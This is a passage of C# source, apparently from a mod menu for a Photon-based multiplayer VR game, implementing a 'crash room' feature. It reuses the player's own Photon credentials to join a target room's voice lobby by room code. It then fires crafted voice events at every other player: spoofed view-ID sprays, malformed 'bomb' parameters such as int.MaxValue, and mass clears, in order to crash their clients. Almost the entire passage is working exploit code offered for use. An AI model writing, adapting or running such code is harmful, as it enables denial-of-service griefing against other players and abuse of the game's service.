                    string code = iiMenu.Frontend.Keyboard.keyboardInput;
                    if (string.IsNullOrWhiteSpace(code))
                    {
                        Notifications.SendFormat("red", "ERROR", "You must enter a room code.");
                        return;
                    }

                    Coroutines.instance.StartCoroutine(CrashRoutine(code.Trim().ToUpperInvariant()));
                }, null, "Done", "Cancel");
        }

        private static IEnumerator CrashRoutine(string roomCode)
        {
            if (_running)
            {
                Notifications.SendFormat("yellow", "CRASH ROOM", "A room crash is already running.");
                yield break;
            }

            string suffix = PhotonVoiceNetwork.VoiceRoomNameSuffix;
            if (roomCode.EndsWith(suffix))
                roomCode = roomCode.Substring(0, roomCode.Length - suffix.Length);

            AuthenticationValues auth = null;
            try { auth = PhotonNetwork.AuthValues?.CopyTo(new AuthenticationValues()); } catch { }

            if (auth == null)
            {
                Notifications.SendFormat("red", "ERROR", "Photon auth is not ready. Join any room once, then try again.");
                yield break;
            }

            _running = true;

            int localViewId = GetLocalVoiceViewId();

            PhotonVoiceNetwork voice = null;
            bool touchedVoice = false;
            bool prevAutoConnect = true;
            bool prevAutoLeave = true;
            bool rejoinVoice = false;

            if (PhotonNetwork.InRoom)
            {
                voice = ManagerRegistry.PhotonVoiceNetwork;
                if (voice != null && voice.Client != null)
                {
                    prevAutoConnect = voice.AutoConnectAndJoin;
                    prevAutoLeave = voice.AutoLeaveAndDisconnect;
                    touchedVoice = true;

                    try
                    {
                        voice.AutoConnectAndJoin = false;
                        voice.AutoLeaveAndDisconnect = false;

                        if (voice.Client.State != ClientState.Disconnected)
                        {
                            rejoinVoice = true;
                            voice.Client.Disconnect();
                        }
                    }
                    catch { }

                    if (rejoinVoice)
                    {
                        float voiceDeadline = Time.time + 5f;
                        while (voice != null && voice.Client != null &&
                               voice.Client.State != ClientState.Disconnected && Time.time < voiceDeadline)
                            yield return null;
                    }
                }
            }

            LoadBalancingTransport bot = null;
            string joinedRegion = null;

            foreach (string region in BuildRegions())
            {
                bot = new LoadBalancingTransport();
                bot.ClientType = ClientAppType.Voice;
                bot.AuthValues = auth;

                try { bot.SerializationProtocol = PhotonNetwork.NetworkingClient.SerializationProtocol; } catch { }
                try { bot.EncryptionMode = PhotonNetwork.NetworkingClient.EncryptionMode; } catch { }
                try { bot.AuthMode = PhotonNetwork.NetworkingClient.AuthMode; } catch { }

                AppSettings baseSettings = PhotonNetwork.PhotonServerSettings.AppSettings;
                AppSettings settings = new AppSettings
                {
                    AppIdRealtime = baseSettings.AppIdRealtime,
                    AppIdVoice = string.IsNullOrEmpty(baseSettings.AppIdVoice) ? baseSettings.AppIdRealtime : baseSettings.AppIdVoice,
                    AppVersion = baseSettings.AppVersion,
                    FixedRegion = region,
                    UseNameServer = baseSettings.UseNameServer
                };

                bool joinFailed = false;
                bot.OpResponseReceived += (OperationResponse response) =>
                {
                    if (response.OperationCode == JoinRoomOperation && response.ReturnCode != 0)
                        joinFailed = true;
                };

                bool started = false;
                try { bot.ConnectUsingSettings(settings); started = true; } catch { }

                bool connected = false;
                if (started)
                {
                    float deadline = Time.time + 8f;
                    while (bot != null && bot.State != ClientState.ConnectedToMasterServer &&
                           bot.State != ClientState.Disconnected && Time.time < deadline)
                    {
                        bot.Service();
                        yield return null;
                    }

                    connected = bot != null && bot.State == ClientState.ConnectedToMasterServer;
                }

                if (!connected)
                {
                    DisposeBot(bot);
                    bot = null;
                    continue;
                }

                try { bot.OpJoinRoom(new EnterRoomParams { RoomName = roomCode + suffix }); }
                catch { }

                float joinDeadline = Time.time + 8f;
                while (bot != null && !bot.InRoom && !joinFailed &&
                       bot.State != ClientState.Disconnected && Time.time < joinDeadline)
                {
                    bot.Service();
                    yield return null;
                }

                if (bot != null && bot.InRoom)
                {
                    joinedRegion = region;
                    break;
                }

                DisposeBot(bot);
                bot = null;
            }

            if (bot == null || joinedRegion == null)
            {
                Notifications.SendFormat("red", "CRASH ROOM", $"Could not find {roomCode} in any region.");
                RestoreLocalVoice(voice, touchedVoice, prevAutoConnect, prevAutoLeave, rejoinVoice);
                _running = false;
                yield break;
            }

            List<int> actors = new List<int>();
            try
            {
                foreach (Player player in bot.CurrentRoom.Players.Values)
                {
                    if (player != null && player.ActorNumber != bot.LocalPlayer.ActorNumber && !player.IsInactive)
                        actors.Add(player.ActorNumber);
                }
            }
            catch { }

            if (actors.Count == 0)
            {
                Notifications.SendFormat("yellow", "CRASH ROOM", $"{roomCode}'s voice lobby is empty.");
                DisposeBot(bot);
                RestoreLocalVoice(voice, touchedVoice, prevAutoConnect, prevAutoLeave, rejoinVoice);
                _running = false;
                yield break;
            }

            int[] targets = actors.ToArray();
            List<int> guesses = BuildSprayGuesses(targets);

            Notifications.SendFormat("purple", "CRASH ROOM",
                $"Joined {roomCode}'s voice lobby ({joinedRegion}, {targets.Length} player(s)). Crashing...");

            yield return Wait(bot, 0.5f);

            int userData = localViewId > 0 ? localViewId : guesses.Count > 0 ? guesses[0] * 1000 + 1 : 1;

            for (int pass = 0; pass < 2; pass++)
            {
                if (guesses.Count > 0)
                    yield return Spray(bot, targets, guesses);

                SendBombs(bot, targets, userData);
                yield return Wait(bot, 0.35f);

                SendClear(bot, targets);
                yield return Wait(bot, 0.5f);

                if (bot == null || !bot.InRoom)
                    break;
            }

            if (bot != null && bot.InRoom)
                Notifications.SendFormat("green", "CRASH ROOM", $"Crashed {targets.Length} player(s) in {roomCode}.");

            DisposeBot(bot);
            RestoreLocalVoice(voice, touchedVoice, prevAutoConnect, prevAutoLeave, rejoinVoice);
            _running = false;
        }

        private static void RestoreLocalVoice(PhotonVoiceNetwork voice, bool touched, bool autoConnect, bool autoLeave, bool rejoin)
        {
            if (!touched || voice == null)
                return;

            try { voice.AutoConnectAndJoin = autoConnect; } catch { }
            try { voice.AutoLeaveAndDisconnect = autoLeave; } catch { }

            if (rejoin)
            {
                try { voice.ConnectAndJoinRoom(); } catch { }
            }
        }

        private static IEnumerator Spray(LoadBalancingTransport bot, int[] targets, List<int> guesses)
        {
            for (int start = 0; start < guesses.Count; start += SprayBatch)
            {
                int count = Math.Min(SprayBatch, guesses.Count - start);
                object[] infos = new object[count];

                for (int i = 0; i < count; i++)
                {
                    int guess = guesses[start + i];
                    int viewId = guess * 1000 + 1;
                    byte voiceId = (byte)(1 + start + i);

                    infos[i] = new Dictionary<byte, object>
                    {
                        { 1, voiceId },
                        { 2, 16000 },
                        { 3, 2 },
                        { 4, int.MaxValue },
                        { 5, 16000 },
                        { 6, 0 },
                        { 7, 0 },
                        { 8, 0 },
                        { 9, 0 },
                        { 10, viewId },
                        { 11, (byte)0 },
                        { 12, Codec.AudioOpus }
                    };
                }

                object[] payload = { (byte)0, (byte)1, infos };

                try
                {
                    bot.OpRaiseEvent(VoiceEventCode, payload,
                        new RaiseEventOptions { TargetActors = targets }, SendOptions.SendReliable);
                }
                catch { }

                Flush(bot);
                yield return Wait(bot, 0.05f);

                if (bot == null || !bot.InRoom)
                    yield break;
            }
        }

        private static void SendBombs(LoadBalancingTransport bot, int[] targets, int userData)
        {
            foreach (int[] bomb in Bombs)
            {
                Dictionary<byte, object> info = new Dictionary<byte, object>
                {
                    { 1, (byte)(200 + bomb[0]) },
                    { 2, bomb[1] },
                    { 3, bomb[2] },
                    { 4, bomb[3] },
                    { 5, bomb[4] },
                    { 6, 0 },
                    { 7, 0 },
                    { 8, 0 },
                    { 9, 0 },
                    { 10, userData },
                    { 11, (byte)0 },
                    { 12, Codec.AudioOpus }
                };

                object[] payload = { (byte)0, (byte)1, new object[] { info } };

                try
                {
                    bot.OpRaiseEvent(VoiceEventCode, payload,
                        new RaiseEventOptions { TargetActors = targets }, SendOptions.SendReliable);
                }
                catch { }
            }

            Flush(bot);
        }

        private static void SendClear(LoadBalancingTransport bot, int[] targets)
        {
            byte[] ids = new byte[255];
            for (int i = 0; i < ids.Length; i++)
                ids[i] = (byte)(i + 1);

            object[] payload = { (byte)0, (byte)2, ids };

            try
            {
                bot.OpRaiseEvent(VoiceEventCode, payload,
                    new RaiseEventOptions { TargetActors = targets }, SendOptions.SendReliable);
            }
            catch { }

            Flush(bot);
        }

        private static IEnumerator Wait(LoadBalancingTransport bot, float seconds)
        {
            float end = Time.time + seconds;
            while (bot != null && Time.time < end)
            {
                bot.Service();
                yield return null;
            }
        }

        private static void Flush(LoadBalancingTransport bot)
        {
            try
            {
                while (bot.LoadBalancingPeer.SendOutgoingCommands()) { }
            }
            catch { }
        }

        private static void DisposeBot(LoadBalancingTransport bot)
        {
            if (bot == null)
                return;

            try { if (bot.InRoom) bot.OpLeaveRoom(false); } catch { }
            try { bot.Service(); } catch { }
            try { bot.Disconnect(); } catch { }
            try { bot.Dispose(); } catch { }
        }

        private static List<int> BuildSprayGuesses(int[] targets)
        {
            List<int> guesses = new List<int>();
            if (targets == null || targets.Length == 0)
                return guesses;

            int lowest = targets.Min();
            for (int offset = -SprayWindow; offset <= SprayWindow; offset++)
            {
                int guess = lowest + offset;
                if (guess <= 0 || guesses.Contains(guess))
                    continue;

                guesses.Add(guess);
                if (guesses.Count >= 250)
                    break;
            }

            return guesses;
        }

        private static List<string> BuildRegions()
        {
            List<string> regions = new List<string>();

            try
            {
                string current = PhotonNetwork.CloudRegion;
                if (!string.IsNullOrEmpty(current))
                {
                    int slash = current.IndexOf('/');
                    if (slash > 0)
                        current = current.Substring(0, slash);
                    if (!string.IsNullOrEmpty(current))
                        regions.Add(current);
                }
            }
            catch { }

            foreach (string region in new[] { "us", "eu", "usw" })
                if (!regions.Contains(region))
                    regions.Add(region);

            return regions;
        }

        private static int GetLocalVoiceViewId()
        {
            try
            {
                VRRig rig = References.LocalRig;
                if (rig != null && rig.myPhotonVoiceView != null)
                {
                    PhotonView view = rig.myPhotonVoiceView.GetComponent<PhotonView>();
                    if (view != null && view.ViewID > 0)
                        return view.ViewID;
                }
            }
            catch { }

            try
            {
                foreach (PhotonView view in PhotonNetwork.PhotonViewCollection)
                {
                    if (view != null && view.ViewID > 0 && view.Owner != null && view.Owner.IsLocal &&
                        view.GetComponent<PhotonVoiceView>() != null)
                        return view.ViewID;
                }
            }
            catch { }

            return 0;
        }
    }
    }
}
